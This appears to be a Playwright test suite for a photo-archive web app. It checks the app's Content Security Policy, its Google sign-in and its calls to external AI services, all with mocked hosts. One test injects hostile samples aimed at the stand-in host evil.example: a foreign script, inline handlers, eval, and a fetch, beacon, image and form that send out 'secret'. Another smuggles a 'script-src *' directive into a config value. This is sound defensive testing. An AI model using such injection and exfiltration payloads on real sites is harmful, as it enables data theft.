import { test as base, expect } from '@playwright/test';
import { contentSecurityPolicy } from '../vite.csp';

const CORS = { 'access-control-allow-origin': '*', 'access-control-allow-headers': '*', 'access-control-allow-methods': '*' };
const STORAGE_IMAGE = 'https://firebasestorage.googleapis.com/v0/b/demo-ftb.firebasestorage.app/o/photos%2Fone%2Foriginal.png?alt=media&token=t';

/**
 * `violations`: everything the policy refused on the page. Must be empty unless a test empties it.
 * `mock(pattern, handler)`: answers an outside address; anything else outside the app is an error.
 * Playwright answers only requests that the policy has let through.
 */
const test = base.extend({
  violations: [async ({ page }, use) => {
    const violations = [];
    await page.exposeFunction('reportViolation', violation => { violations.push(violation); });
    await page.addInitScript(() => document.addEventListener('securitypolicyviolation', event =>
      window.reportViolation(`${event.effectiveDirective} ${event.blockedURI}`)));
    await use(violations);
    expect(violations).toEqual([]);
  }, { auto: true }],
  outside: [async ({ context, baseURL }, use) => {
    const outside = { requests: [], unexpected: [] };
    const origin = new URL(baseURL).origin;
    await context.route(url => url.protocol.startsWith('http') && url.origin !== origin, route => {
      outside.unexpected.push(route.request().url());
      return route.abort();
    });
    outside.mock = (pattern, handler) => context.route(pattern, async route => {
      const request = route.request();
      if (request.method() === 'OPTIONS') return route.fulfill({ status: 204, headers: CORS });
      outside.requests.push(request.url());
      const answer = await handler(request);
      return route.fulfill({ ...answer, headers: { ...CORS, ...answer.headers } });
    });
    await use(outside);
    expect(outside.unexpected).toEqual([]);
  }, { auto: true }],
});

const drawing = page => page.evaluate(() => {
  const canvas = document.createElement('canvas'); canvas.width = 640; canvas.height = 480;
  const context = canvas.getContext('2d');
  context.fillStyle = '#8ab0ce'; context.fillRect(0, 0, 640, 300);
  context.fillStyle = '#5c774c'; context.fillRect(0, 300, 640, 180);
  context.fillStyle = '#785039'; context.fillRect(180, 160, 260, 220);
  return canvas.toDataURL().split(',')[1];
}).then(data => Buffer.from(data, 'base64'));

/** Opens the archive of this browser (the build itself starts in cloud mode) with one uploaded photo. */
const openLocalArchive = async (page, storage = {}) => {
  await page.addInitScript(storage => {
    for (const [name, value] of Object.entries(storage)) if (localStorage.getItem(name) === null) localStorage.setItem(name, value);
  }, { 'ancestry-lens-settings': JSON.stringify({ language: 'en', storageType: 'local', slideSeconds: 60 }), ...storage });
  await page.goto('./');
  await page.getByRole('button', { name: 'Upload Photos', exact: true }).click();
  const buffer = await drawing(page);
  await page.locator('input[type=file]').setInputFiles({ name: 'house.png', mimeType: 'image/png', buffer });
  await expect(page.getByRole('img', { name: 'Family Photo', exact: true })).toBeVisible();
  return buffer;
};
// In Safari, Firebase loads the sign-in library when the app starts and shows nothing until it answers;
// elsewhere on the first click.
const mockSignInLibrary = async outside => {
  // Stands in for Google's iframe library: the same iframe, without the message channel to it.
  await outside.mock('https://apis.google.com/js/api.js**', () => ({ contentType: 'text/javascript', body: `
    const iframe = { restyle: async () => {}, ping: async done => done(),
      register: (name, handler) => { window.fireAuthEvent = authEvent => handler({ authEvent }); },
      send: (type, message, done) => { setTimeout(() => { try { done([{ webStorageSupport: true }]); } catch { /* the SDK throws after every answer */ } }); } };
    const context = { open: ({ url, where }, opened) => new Promise(resolve => {
      const element = document.createElement('iframe');
      element.onload = () => resolve(opened(iframe)); element.src = url; where.appendChild(element);
    }) };
    window.gapi = { load: (name, { callback }) => callback(), iframes: { getContext: () => context, CROSS_ORIGIN_IFRAMES_FILTER: {} } };
    window[new URL(document.currentScript.src).searchParams.get('onload')]();` }));
  await outside.mock('https://demo-ftb.firebaseapp.com/__/auth/**', () => ({ contentType: 'text/html', body: '<title>auth</title>' }));
};
const PAUSED = { 'ancestry-lens-recognition-paused': 'true', 'ancestry-lens-similarity-paused': 'true' };
const openEditor = async page => {
  await page.getByRole('img', { name: 'Family Photo', exact: true }).click();
  return page.getByRole('dialog', { name: 'Photo Details', exact: true });
};
/**
 * Waits for a MediaPipe result. MediaPipe needs WebGL in a worker, which headless WebKit on Linux does
 * not have; there it is enough that the policy let its WebAssembly compile and the model start.
 */
const watchMediaPipe = page => {
  const output = [];
  page.on('console', message => output.push(message.text()));
  return async result => {
    const state = async () => {
      if (await result.isVisible()) return 'finished';
      const has = text => output.some(line => line.includes(text));
      return test.info().project.name === 'webkit' && has("Couldn't create webGL 1 context") && has('Graph successfully started running') ? 'started, no WebGL' : 'running';
    };
    await expect.poll(state, { timeout: 60000 }).not.toBe('running');
    output.length = 0;
  };
};
const loaded = image => expect.poll(() => image.evaluate(element => element.complete && element.naturalWidth)).toBeTruthy();

test('the policy comes before anything it governs and allows no inline script or eval', async ({ page, outside }) => {
  await mockSignInLibrary(outside);
  const html = await (await page.request.get('./')).text();
  const [, policy] = html.match(/<meta http-equiv="Content-Security-Policy" content="([^"]*)"/);
  const position = html.indexOf('Content-Security-Policy');
  expect(position).toBeLessThan(html.search(/<(script|style|link)\b/));
  expect(html.indexOf('<meta charset')).toBeLessThan(position);
  const directives = Object.fromEntries(policy.split('; ').map(part => [part.split(' ')[0], part.split(' ').slice(1)]));
  expect(directives['default-src']).toEqual(["'none'"]);
  expect(directives['script-src']).toEqual(["'self'", expect.stringMatching(/^'sha256-.{44}'$/), "'wasm-unsafe-eval'", 'https://apis.google.com']);

  // The hashed inline script runs: it applies the saved theme before the first paint.
  await page.addInitScript(() => localStorage.setItem('ftb-theme', 'dark'));
  await page.goto('./');
  await expect(page.locator('html')).toHaveAttribute('data-theme', 'dark');
});

test('Google sign-in runs through and the cloud archive is read', async ({ page, outside, context }) => {
  await mockSignInLibrary(outside);
  const part = value => Buffer.from(JSON.stringify(value)).toString('base64url');
  const now = Math.floor(Date.now() / 1000);
  const idToken = `${part({ alg: 'none' })}.${part({ sub: 'u', user_id: 'u', iat: now, exp: now + 3600 })}.x`;
  await outside.mock('https://identitytoolkit.googleapis.com/**', request => ({ json:
    request.url().includes('/projects') ? { projectId: 'demo-ftb', authorizedDomains: ['localhost'] }
      : request.url().includes('accounts:lookup') ? { users: [{ localId: 'u', email: 'someone@example.com' }] }
      : { localId: 'u', email: 'someone@example.com', idToken, refreshToken: 'refresh', expiresIn: '3600', providerId: 'google.com' } }));
  await outside.mock('https://securetoken.googleapis.com/**', () => ({ json: { access_token: idToken, refresh_token: 'refresh', expires_in: '3600', user_id: 'u' } }));
  await outside.mock('https://firestore.googleapis.com/**', () => ({ status: 503, body: '' }));
  await outside.mock('https://www.google.com/images/cleardot.gif**', () => ({ contentType: 'image/gif', body: Buffer.from('R0lGODlhAQABAAAAACH5BAEKAAEALAAAAAABAAEAAAICTAEAOw==', 'base64') }));

  await page.goto('./');
  const popupOpened = page.waitForEvent('popup');
  await page.getByRole('button', { name: 'Sign in with Google', exact: true }).click();
  const popup = await popupOpened;
  await popup.waitForURL('https://demo-ftb.firebaseapp.com/__/auth/handler?**');
  await page.waitForFunction(() => window.fireAuthEvent);
  await page.evaluate(eventId => window.fireAuthEvent({ type: 'signInViaPopup', eventId, sessionId: 's', urlResponse: 'https://demo-ftb.firebaseapp.com/__/auth/handler?code=c', tenantId: null, postBody: null }),
    new URL(popup.url()).searchParams.get('eventId'));

  // Signed in: the popup and the sign-in panel are gone, and the archive is being read. When Firestore
  // cannot open its channel it also asks google.com whether the network is up.
  await expect(page.getByRole('button', { name: 'Sign in with Google', exact: true })).toHaveCount(0);
  await expect.poll(() => context.pages().length).toBe(1);
  await expect.poll(() => [...new Set(outside.requests.map(url => new URL(url).host))].sort()).toEqual([
    'apis.google.com', 'demo-ftb.firebaseapp.com', 'firestore.googleapis.com', 'identitytoolkit.googleapis.com', 'www.google.com',
  ]);

  // An hour later the session is renewed elsewhere.
  await page.evaluate(() => fetch('https://securetoken.googleapis.com/v1/token?key=demo-key', { method: 'POST' }));
  // Google's real library reports its loading times; the stand-in does not.
  await outside.mock('https://apis.google.com/js/gen_204**', () => ({ status: 204 }));
  await page.evaluate(() => fetch('https://apis.google.com/js/gen_204?c=1', { method: 'POST' }));
});

test('the sign-in frame of the built-in project is allowed, also on a domain of its own', () => {
  const frames = authDomain => contentSecurityPolicy(JSON.stringify({ authDomain })).transformIndexHtml
    .handler('<head><meta charset="UTF-8" /></head>').match(/frame-src ([^;]*)/)[1].split(' ');
  const defaults = ['https://*.firebaseapp.com', 'https://*.web.app'];
  expect(frames('demo-ftb.firebaseapp.com')).toEqual(defaults);
  expect(frames('login.example.com')).toEqual([...defaults, 'https://login.example.com']);
  expect(frames('login.example.com; script-src *')).toEqual(defaults);
});

test('a local archive works: upload, on-device analysis, tree, documents', async ({ page }) => {
  test.setTimeout(120000);
  const mediaPipe = watchMediaPipe(page);
  const buffer = await openLocalArchive(page);

  // Face signatures (ONNX) and scene fingerprints (MediaPipe) in their workers.
  await page.getByRole('button', { name: 'Jobs', exact: true }).click();
  const jobs = page.locator('#jobs-popup');
  await expect(jobs.getByRole('status').first()).toContainText('1/1', { timeout: 60000 });
  await mediaPipe(jobs.getByRole('status').nth(1).filter({ hasText: '1/1' }));
  await page.keyboard.press('Escape');

  // Face boxes (MediaPipe): the drawing has no faces, and saying so takes a complete run.
  const editor = await openEditor(page);
  await editor.getByRole('button', { name: 'Tag People', exact: true }).click();
  await mediaPipe(editor.getByText('No faces found.', { exact: false }));
  await page.keyboard.press('Escape');
  await page.keyboard.press('Escape');
  // An archive in a folder has blob: images, and the analysis and captions read them with fetch().
  expect(await page.evaluate(() => fetch(URL.createObjectURL(new Blob(['image']))).then(response => response.text()))).toBe('image');

  await page.getByRole('button', { name: 'Family tree', exact: true }).click();
  await page.getByRole('combobox', { name: 'Your name', exact: true }).fill('Anna');
  await page.getByRole('button', { name: 'Start my tree', exact: true }).click();
  await expect(page.getByRole('button', { name: 'Select Anna', exact: true })).toBeVisible();

  // Playwright's WebKit pages are private windows, where WebKit cannot store the page files in IndexedDB.
  if (test.info().project.name === 'webkit') return;
  await page.getByRole('button', { name: 'Documents', exact: true }).first().click();
  await page.getByRole('button', { name: 'Add document', exact: true }).first().click();
  await page.locator('input[type=file]').setInputFiles({ name: 'letter.png', mimeType: 'image/png', buffer });
  const document = page.getByRole('dialog', { name: 'Document details', exact: true });
  await expect(document.getByRole('list', { name: 'Pages' }).getByRole('listitem')).toHaveCount(1);
  await loaded(document.locator('img').first());
});

test('captions and restoration reach Gemini, Claude and fal.ai', async ({ page, outside }) => {
  let restored;
  await outside.mock('https://generativelanguage.googleapis.com/**', request => ({ json: { candidates: [{ content: { parts: [
    request.postData().includes('imageConfig') ? { inlineData: { mimeType: 'image/png', data: restored } } : { text: JSON.stringify({ description: 'Seen by Gemini.', location: '', people_count: 0 }) },
  ] } }] } }));
  await outside.mock('https://api.anthropic.com/**', () => ({ json: { id: 'm', type: 'message', role: 'assistant', model: 'claude', stop_reason: 'end_turn',
    content: [{ type: 'text', text: JSON.stringify({ description: 'Seen by Claude.', location: '', people_count: 0 }) }], usage: { input_tokens: 1, output_tokens: 1 } } }));
  await outside.mock('https://queue.fal.run/**', request => ({ json: request.method() === 'POST' ? { request_id: 'r' }
    : request.url().includes('/status') ? { status: 'COMPLETED', request_id: 'r' }
    : { images: [{ url: 'https://v3.fal.media/files/a/result.png', content_type: 'image/png' }] } }));
  await outside.mock('https://v3.fal.media/**', () => ({ contentType: 'image/png', body: Buffer.from(restored, 'base64') }));

  restored = (await openLocalArchive(page, { ...PAUSED, 'ancestry-lens-gemini-key': 'k', 'ancestry-lens-claude-key': 'k', 'ancestry-lens-fal-key': 'k' })).toString('base64');
  for (const [caption, restoration, text] of [['gemini', 'gemini', 'Seen by Gemini.'], ['claude', 'flux', 'Seen by Claude.']]) {
    await page.evaluate(([caption, restoration]) => {
      localStorage.setItem('ancestry-lens-caption-provider', caption); localStorage.setItem('ancestry-lens-restoration-provider', restoration);
    }, [caption, restoration]);
    await page.reload();
    await page.locator('main img').first().click();
    const editor = page.getByRole('dialog', { name: 'Photo Details', exact: true });
    await editor.getByRole('textbox', { name: 'Description', exact: true }).fill('');
    await editor.getByRole('button', { name: 'Describe with AI', exact: true }).click();
    await expect(editor.getByRole('textbox', { name: 'Description', exact: true })).toHaveValue(text);
    const answered = outside.requests.length;
    await editor.getByRole('button', { name: /Restore/ }).filter({ hasText: /Restore & Colorize|Re-Restore/ }).click();
    await expect.poll(() => outside.requests.length).toBeGreaterThan(answered);
    await expect(editor.getByRole('button', { name: 'Re-Restore', exact: true })).toBeEnabled();
    await expect(editor.getByRole('alert')).toHaveCount(0);
  }
  expect(outside.requests.some(url => url.startsWith('https://v3.fal.media/'))).toBe(true);
});

test('photos kept in Firebase Storage are shown, scaled and analysed', async ({ page, outside }) => {
  const mediaPipe = watchMediaPipe(page);
  const buffer = await openLocalArchive(page, PAUSED);
  await outside.mock('https://firebasestorage.googleapis.com/**', () => ({ contentType: 'image/png', body: buffer }));
  // The uploaded photo becomes one whose images are in the cloud, without a thumbnail.
  await page.evaluate(url => new Promise((resolve, reject) => {
    const opening = indexedDB.open('ancestry-lens-archive');
    opening.onsuccess = () => {
      const transaction = opening.result.transaction('photos', 'readwrite'), store = transaction.objectStore('photos');
      store.getAll().onsuccess = event => {
        const { thumbnailUrl, thumbnailSource, ...photo } = event.target.result[0];
        store.put({ ...photo, originalUrl: url });
      };
      transaction.oncomplete = () => { opening.result.close(); resolve(); };
      transaction.onabort = () => reject(transaction.error);
    };
  }), STORAGE_IMAGE);
  await page.reload();
  await loaded(page.getByRole('img', { name: 'Family Photo', exact: true })); // its thumbnail is made in the page

  await page.getByRole('button', { name: 'Play slideshow', exact: true }).click();
  const slideshow = page.getByRole('dialog', { name: 'Slideshow', exact: true });
  await loaded(slideshow.locator('img').first()); // scaled in a worker
  await page.keyboard.press('Escape');

  const editor = await openEditor(page);
  await loaded(editor.getByRole('img', { name: 'Main view', exact: true }));
  await editor.getByRole('button', { name: 'Tag People', exact: true }).click(); // read with fetch()
  await mediaPipe(editor.getByText('No faces found.', { exact: false }));
  expect(await page.evaluate(url => fetch(url, { method: 'POST', body: 'x' }).then(response => response.status), STORAGE_IMAGE)).toBe(200);
});

test('injected code, foreign requests, frames and forms are refused', async ({ page, violations, outside }) => {
  await mockSignInLibrary(outside);
  // Everything here would be answered if the policy let it out.
  await outside.mock('https://evil.example/**', () => ({ contentType: 'text/javascript', body: 'window.injected = "foreign script"' }));
  await page.goto('./');
  await expect(page.getByRole('button', { name: 'Sign in with Google', exact: true })).toBeVisible();
  const result = await page.evaluate(async () => {
    const settled = element => new Promise(resolve => { element.onload = () => resolve('loaded'); element.onerror = () => resolve('refused'); });
    const add = (tag, properties) => { const element = Object.assign(document.createElement(tag), properties); const done = settled(element); document.body.append(element); return done; };
    document.body.append(Object.assign(document.createElement('script'), { textContent: 'window.injected = "inline script"' }));
    document.body.insertAdjacentHTML('beforeend', '<img src="data:," onerror="window.injected = \'handler\'">');
    const outcome = {
      // In a task of its own: eval() directly in page.evaluate() is exempt from the policy.
      evaluated: await new Promise(resolve => setTimeout(() => { try { resolve((0, eval)('"evaluated"')); } catch { resolve('refused'); } })),
      script: await add('script', { src: 'https://evil.example/a.js' }),
      image: await add('img', { src: 'https://evil.example/?key=secret' }),
      fetch: await fetch('https://evil.example/', { method: 'POST', body: 'secret' }).then(() => 'sent', () => 'refused'),
      beacon: (navigator.sendBeacon('https://evil.example/beacon', 'secret'), 'tried'),
    };
    document.body.append(Object.assign(document.createElement('iframe'), { src: 'https://evil.example/frame' }));
    document.body.append(Object.assign(document.createElement('base'), { href: 'https://evil.example/' }));
    const form = Object.assign(document.createElement('form'), { action: 'https://evil.example/form', method: 'post' });
    document.body.append(form); form.submit();
    await new Promise(resolve => setTimeout(resolve, 500));
    return { ...outcome, injected: window.injected, base: document.baseURI };
  });
  expect(result).toMatchObject({ evaluated: 'refused', script: 'refused', image: 'refused', fetch: 'refused' });
  expect(result.injected).toBeUndefined();
  expect(result.base).not.toContain('evil');
  expect(outside.requests.filter(url => url.includes('evil.example'))).toEqual([]);
  const refused = new Set(violations.splice(0).map(violation => violation.split(' ')[0]));
  for (const directive of ['script-src-elem', 'script-src-attr', 'script-src', 'img-src', 'connect-src', 'frame-src', 'base-uri', 'form-action']) expect([...refused]).toContain(directive);
});
